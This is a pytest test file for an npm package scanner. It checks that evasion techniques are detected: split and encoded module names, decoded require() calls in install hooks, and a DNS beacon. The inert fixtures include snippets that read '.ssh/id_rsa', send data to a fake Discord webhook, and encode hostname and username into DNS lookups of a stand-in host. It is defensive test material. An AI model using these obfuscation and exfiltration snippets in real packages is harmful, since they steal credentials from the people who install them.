"""Evasion techniques: code written so that simple text searches miss it.

Fixtures are inert fragments (see conftest.py) and never executed.
"""

from conftest import manifest

from pkgsentry.analyzers.source import fold_strings
from pkgsentry.models import Severity, Verdict


def rules(report):
    return {f.rule for f in report.findings}


# --- string splitting ----------------------------------------------------------

def test_fold_joins_concatenated_literals_and_keeps_line_numbers():
    text = "a = require('chi' +\n  'ld_' + \"process\");\nb = 1;\n"
    folded = fold_strings(text)
    assert "'child_process'" in folded
    assert folded.count("\n") == text.count("\n")
    assert folded.splitlines()[2] == "b = 1;"


def test_fold_joins_array_join():
    assert fold_strings("p = ['.s', 'sh/', 'conf'].join('');") == "p = '.ssh/conf';"


def test_fold_leaves_real_code_alone():
    assert fold_strings("x = 'a' + name + 'c'; y = ['a', 'b'].join(',');") is None
    assert fold_strings("const s = 'plain';") is None


def test_split_require_is_found_and_flagged(scan):
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": "// INERT FIXTURE\nconst cp = require('child_' + 'process');\n"})
    hit = next(f for f in r.findings if f.rule == "child-process")
    assert hit.line == 2 and hit.severity == Severity.MEDIUM  # LOW, raised for hiding
    assert "split-string-evasion" in rules(r)


def test_split_strings_in_install_hook_are_blocked(scan):
    r = scan({"package.json": manifest(scripts={"postinstall": "node i.js"}),
              "i.js": ("// INERT FIXTURE\n"
                       "const k = read(['.s', 'sh/', 'id_', 'rs', 'a'].join(''));\n"
                       "const u = 'https://disc' + 'ord.com/api/web' + 'hooks/000/FAKE';\n")})
    assert {"credential-path", "exfil-endpoint", "split-string-evasion"} <= rules(r)
    assert r.verdict == Verdict.BLOCK


def test_ordinary_concatenation_is_ok(scan):
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": "module.exports = (n) => 'Hello, ' + n + '!' + ' Welcome' + ' back';\n"})
    assert r.verdict == Verdict.OK and "split-string-evasion" not in rules(r)


# --- encoded strings -------------------------------------------------------------

import pytest

from pkgsentry.analyzers.source import decode_strings

ENCODED_CHILD_PROCESS = {
    "hex escapes": r'require("\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63\x65\x73\x73")',
    "unicode escapes": r'require("\u0063\u0068\u0069\u006c\u0064_process")',
    "char codes": "require(String.fromCharCode(99,104,105,108,100,95,112,114,111,99,101,115,115))",
    "hex buffer": "require(Buffer.from('6368696c645f70726f63657373', 'hex').toString())",
    "base64 buffer": "require(Buffer.from('Y2hpbGRfcHJvY2Vzcw==', 'base64').toString('utf8'))",
    "atob": "require(atob('Y2hpbGRfcHJvY2Vzcw=='))",
    "encoded and split": "require(atob('Y2hpbGRf') + 'process')",
}


@pytest.mark.parametrize("technique", ENCODED_CHILD_PROCESS)
def test_encoded_module_names_are_decoded(scan, technique):
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": f"// INERT FIXTURE\nconst c = {ENCODED_CHILD_PROCESS[technique]};\n"})
    assert {"child-process", "encoded-string-evasion"} <= rules(r), technique
    assert next(f for f in r.findings if f.rule == "child-process").line == 2


def test_decoding_leaves_normal_text_alone():
    # accented text, short escapes and non-text data are not rewritten
    assert decode_strings(r"msg = 'caf\u00e9'; tab = '\x09';") is None
    assert decode_strings("png = Buffer.from('89504e470d0a1a0a', 'hex');") is None


def test_encoded_strings_without_suspicious_meaning_are_ok(scan):
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": r"module.exports = '\u0048\u0065\u006c\u006c\u006f';" + "\n"})
    assert r.verdict == Verdict.OK and "encoded-string-evasion" not in rules(r)


# --- computed require() ---------------------------------------------------------

def test_plugin_loader_is_ok(scan):
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": "module.exports = (dir, name) => require(path.join(dir, name));\n"})
    assert "require-computed" in rules(r)
    assert r.verdict == Verdict.OK


def test_decoded_require_in_install_hook_is_blocked(scan):
    r = scan({"package.json": manifest(scripts={"preinstall": "node i.js"}),
              "i.js": "// INERT FIXTURE\nconst m = require(atob(n));\n"})
    hit = next(f for f in r.findings if f.rule == "require-decoded")
    assert hit.install_time and hit.severity == Severity.CRITICAL
    assert r.verdict == Verdict.BLOCK


def test_internal_loader_with_obfuscation_is_flagged(scan):
    names = " ".join(f"var _0x{i:04x}={i};" for i in range(25))
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": f"// INERT FIXTURE\n{names}\nconst m = module.constructor._load(_0x0001);\n"})
    assert {"module-loader-internals", "chain-obfuscated-behaviour"} <= rules(r)
    assert r.verdict != Verdict.OK


def test_require_of_own_files_is_not_computed(scan):
    # esbuild's install.js: require(path2.join(__dirname, "package.json"))
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": 'var pkg = require(path2.join(__dirname, "package.json"));\n'})
    assert "require-computed" not in rules(r)


# --- DNS exfiltration -------------------------------------------------------------

def test_dns_beacon_probe(scan):
    # Dependency-confusion probes report "I was installed here" through DNS.
    r = scan({"package.json": manifest(name="acme-internal-api", main="i.js"),
              "i.js": ("// INERT FIXTURE\nconst dns = require('dns');\n"
                       "const id = Buffer.from(os.hostname() + ':' + os.userInfo().username).toString('hex');\n"
                       "dns.lookup(`${id}.probe.example.invalid`, () => {});\n")})
    assert {"dns-exfil", "chain-dns-beacon"} <= rules(r)
    assert r.verdict != Verdict.OK


def test_ordinary_dns_use_is_ok(scan):
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": ("const dns = require('dns');\n"
                       "dns.lookup(url.hostname, cb);\n"
                       "dns.resolveSrv(`_mongodb._tcp.${host}`, cb);\n")})
    assert "dns-exfil" not in rules(r) and r.verdict == Verdict.OK


# --- regex literals vs comments ------------------------------------------------------

from pkgsentry.analyzers.source import comment_spans


@pytest.mark.parametrize("code,comments", [
    ("const re = /https?:\\/\\//; run();", []),        # '//' inside a regex
    ("if (/\\/*/.test(s)) run();", []),               # '/*' inside a regex
    ("a = b / c; // note", ["// note"]),               # division, then a comment
    ("x = (a) / 2 / 3; // n", ["// n"]),
    ("return /ab/.test(x) // n", ["// n"]),            # regex after a keyword
    ("s = 'not // one'; /* one */ t = 1", ["/* one */"]),
    ("u = `tpl // not ${x}` // n", ["// n"]),
])
def test_comment_detection(code, comments):
    assert [code[a:b] for a, b in comment_spans(code)] == comments


def test_regex_literal_cannot_hide_code(scan):
    # Before the fix, everything after the regex was treated as a comment.
    r = scan({"package.json": manifest(main="i.js"),
              "i.js": "// INERT FIXTURE\nconst re = /https?:\\/\\//; const k = read('.ssh/id_rsa');\n"})
    hit = next(f for f in r.findings if f.rule == "credential-path")
    assert hit.severity == Severity.MEDIUM and "comment" not in hit.message
